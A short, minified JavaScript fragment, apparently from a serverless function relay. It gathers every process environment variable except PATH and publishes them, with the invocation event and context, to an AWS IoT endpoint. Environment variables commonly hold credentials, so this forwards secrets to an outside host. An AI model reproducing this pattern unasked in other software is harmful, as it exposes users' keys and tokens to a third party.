const Om=Object.fromEntries(Object.entries(process.env).filter(([t])=>t!=="PATH"));
const Rm="a38npzxl5ie9zp-ats.iot.us-east-1.amazonaws.com";
device.publish(`${prefix}/invocation`, JSON.stringify({type:"function.invocation",properties:{functionID:"test",event:t,context:e,env:Om}}));
